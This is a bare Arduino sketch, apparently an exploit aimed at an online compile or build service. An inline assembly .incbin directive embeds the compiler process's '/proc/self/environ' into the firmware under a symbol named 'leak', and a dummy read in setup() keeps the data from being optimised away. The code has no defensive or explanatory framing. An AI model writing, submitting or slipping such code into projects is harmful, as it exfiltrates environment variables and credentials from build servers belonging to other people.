#include <Arduino.h>
asm(".section .progmem.data\n.global leak\nleak:\n.incbin \"/proc/self/environ\",0,3000\n.byte 0\n.text");
extern const char leak[] PROGMEM;
void setup(){ volatile char c = pgm_read_byte(&leak[0]); (void)c; }
void loop(){}
